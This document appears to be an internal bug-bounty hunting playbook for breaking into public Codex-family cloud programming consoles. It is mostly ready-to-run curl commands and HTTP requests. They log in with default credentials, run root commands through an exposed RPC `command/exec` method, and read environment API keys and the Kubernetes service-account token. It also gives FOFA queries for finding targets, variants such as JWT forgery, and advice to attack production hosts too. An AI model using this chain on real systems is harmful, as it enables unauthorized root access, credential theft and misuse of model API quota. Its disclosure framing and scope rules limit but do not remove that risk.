# Cloud IDE / Codex-family AI programming platforms: weak credentials → Root RCE → credential chain

> Type: authentication flaw + dangerous RPC + container / cluster credential chain  
> Whether to write it up is decided only by `vuln-report-format.md`. Short table pointers are searched by title.

---

## Codex-family programming console RPC (there is a short table pointer)

Recognise: the public programming console has `/tenant-api/login` + `/codex-api/rpc` (or the same kind of tenant login + Codex RPC). Not the bash tool on the conversation endpoint (that shot is in `agent-tool-exec-test.md`), and not reading environ through VS Code without a login wall (that shot is in `path-traversal-lfi-test.md`).

Attack: the current site. Take a session with the bare default credentials, then `command/exec` / `fs/*` / `env`. Without a Cookie also try `meta/methods`. Once recognised, only attack the current site, opening a new seed with FOFA is forbidden.

Counts as confirmed: root, and the hostname looks like a persistent compute Pod, and the cluster SA or the model Key can be read out.

False positives: wildcard-certificate temporary instances are destroyed at any time; login only with no RPC; the model only claims in words that it executed. A half chain (login only) keeps digging for the RPC, it does not enter the short table as a confirmed break.

---

## 1. Pattern profile (test it as soon as you see it)

| Feature | Example |
|------|------|
| Domain / product | AI programming assistant, playbook, Codex-family console (do not pin one vendor) |
| Path | `/tenant-api/login`, `/codex-api/rpc`, `/tenant-api/*` |
| Framework traces | OpenAI Codex, `@openai/codex`, thread/model RPC |
| Environment | dev / pre / fat / gray / sandbox (**scan the DEV exposed to the public first**, then look for the production equivalent) |
| Default credentials | the bare default login of a console of this shape (`admin/admin` and the like), **not** a wordlist for every site's login form |

**One-line chain:**

```
weak credentials / unauthorized login → tenant session (JWT/Cookie)
  → POST /codex-api/rpc method=command/exec (root)
  → env / fs read the cluster SA + model API Key + invite code
  → quota consumption / potential lateral movement / persistence
```

---

## 2. Minimal probe matrix (per candidate host)

### 2.1 Fingerprint

```bash
# login surface
curl -sk -o /dev/null -w "%{http_code}" -X POST "https://HOST/tenant-api/login" \
  -H "Content-Type: application/json" -d '{"username":"x","password":"y"}'

# RPC surface (with no Cookie also look at the error shape: 401 vs method not found vs passed through)
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -d '{"method":"meta/methods","params":{}}'
```

Liveness signals:
- Login returns JSON (userId / session / wrong password) instead of a site-wide 405 HTML page
- RPC returns a JSON-RPC shape / a methods list / an explicit not-logged-in error
- The frontend title contains codex / playbook / programming console

### 2.2 Weak credentials (login)

Only attack the **current site**, the bare default login of a console of this shape (`dig-scope` §4.1.1: a wordlist for the login form is not a must). One shot:

```bash
curl -sk -X POST "https://HOST/tenant-api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin"}' -D -
```

Common: `admin/admin`, `admin/123456`; if there is `TENANT_ADMIN_USERNAMES` / an invite code, use it as the key. No entry point or disproved → stop, do not grind the captcha.

Success: `Set-Cookie: tenant_session=...` or the body contains `userId` + admin identity.

### 2.3 RCE / files / meta methods (after login)

```bash
# method enumeration
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -b "tenant_session=SESSION" \
  -d '{"method":"meta/methods","params":{}}'

# command execution (minimal proof: id / whoami / hostname)
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -b "tenant_session=SESSION" \
  -d '{"method":"command/exec","params":{"command":["id"]}}'

# directory / read file
-d '{"method":"fs/readDirectory","params":{"path":"/"}}'
-d '{"method":"fs/readFile","params":{"path":"/etc/os-release"}}'

# environment variables (keys)
-d '{"method":"command/exec","params":{"command":["env"]}}'

# cluster SA (if the container is inside a cluster)
-d '{"method":"command/exec","params":{"command":["cat","/var/run/secrets/kubernetes.io/serviceaccount/token"]}}'
```

**Dangerous method list (a hit is immediately high value):**

| method | Meaning |
|--------|------|
| `command/exec` | arbitrary command |
| `fs/readFile` / `fs/writeFile` / `fs/remove` / `fs/readDirectory` | file system |
| `meta/methods` | capability surface enumeration |
| `thread/start` / `model/list` | AI sessions and models (consumes Key) |
| git-related RPC | code repository read / write |

---

## 3. How to write the impact proof so it holds up (SRC)

Priority order of evidence:

1. **Root RCE**: `id` → `uid=0(root)` (minimal, reproducible)
2. **Environment and persistent service**: the hostname looks like a compute Pod name ≠ random temporary sandbox wording
3. **Keys**: model `*_API_KEY` (the report may mask the middle section)
4. **Cluster**: `KUBERNETES_SERVICE_HOST` + the SA token is readable
5. **Invite code / admin username**: a persistent account can be registered
6. **Width of the RPC surface**: 80+ methods, excerpting a dangerous list is enough

**Write the boundaries clearly:**
- Whether it is public and unauthorized / only weak credentials
- Whether it is root, whether it is inside the cluster
- Whether the Key can be used to consume external model quota
- DEV vs production: if only DEV, mark the environment in the body; if you can find a **production equivalent**, attacking it as well is safer

**False positives pinned once more:** a wildcard-certificate temporary instance is destroyed at any time → does not count as a confirmed break. A persistent compute surface + a credential chain is what gets written up. A half chain (login only, no RPC) keeps getting dug, it does not enter the table as a confirmed break.

---

## 4. How to find the assets

**Only attack the current site.** Once you recognise `/tenant-api/login`, `/codex-api/rpc`, attack §2 on this host; opening a new seed the moment you recognise it, or FOFA-ing the whole internet for the same skin, is forbidden (hunt-iter opening; `dig-scope` one-seed closed loop). High quality root domains only flow back, search only after the remaining live surface of this seed is dug.

The statements below are **only for when the seed of this task is already the Codex / programming console line**, to look through the results of this seed; recognising the same framework does not mean opening another factory:

```
body="/codex-api/rpc" || body="/tenant-api/login"
body="codex-api" && body="tenant"
body="@openai/codex" || body="command/exec"
```

The `tenant-api`, `codex-api`, RPC methods and invite codes in the current site's JS go with this site's checklist, do not use them to open a new seed.

---

## 5. Equivalent variants (do not only know admin/admin)

1. **Zero-auth RPC**: `command/exec` / `meta/methods` directly with no Cookie
2. **Registration endpoint + fixed invite code**: `TENANT_INVITE_CODE` hardcoded in env or in the frontend
3. **JWT weak key / algorithm none**: forge admin in `tenant_session`
4. **WebSocket / another gateway**: the same-origin Codex pushes commands over WS
5. **Sibling of the same seed**: go to the `-dev` / production host for a one-glance diff (only escalate when there is a new path / the response code changed). Opening a new seed with FOFA for this is forbidden
6. **Multi-tenant isolation**: whether a normal user's session can also `command/exec` (vertical unauthorized access RCE)

---

## 6. Operational discipline

- Command execution only does **id / hostname / a read-only cat of a given path**; destructive writes, mining and internal-network brute force are forbidden
- When writing a key into the report, mind the masking policy (if the platform requires the full value, paste it in full, otherwise mask the middle and state the length)
- Do not stop at being able to upload and download; the value of this chain is in **RCE + keys + cluster**
- A half chain (login only, no RCE) keeps digging for the RPC

---

## 7. Reference skeleton (no live site)

| Item | Value |
|----|-----|
| Login | `POST /tenant-api/login` bare default credentials → `tenant_session` |
| RCE | `POST /codex-api/rpc` `command/exec` → root |
| Environment | compute Pod; cluster API intranet |
| Assets on the chain | model Key, SA token, invite code, wide RPC |
| Whether to write it up | only `vuln-report-format.md` counts. Whether DEV is included depends on the SRC criteria; a production equivalent is safer |

Reproduction skeleton (replace HOST / SESSION with the real values of the current site):

```http
POST /tenant-api/login HTTP/1.1
Host: HOST
Content-Type: application/json

{"username":"admin","password":"admin"}
```

```http
POST /codex-api/rpc HTTP/1.1
Host: HOST
Content-Type: application/json
Cookie: tenant_session=SESSION

{"method":"command/exec","params":{"command":["id"]}}
```

---

## 8. One line

**A public Codex-family programming console: on the current site first attack the bare default login and the registration code at `/tenant-api/login`, then attack `command/exec`+`fs/*`+`env` on `/codex-api/rpc`, close the loop with root + cluster + API Key. Once recognised, only attack the current site, prioritise the persistent production surface.**
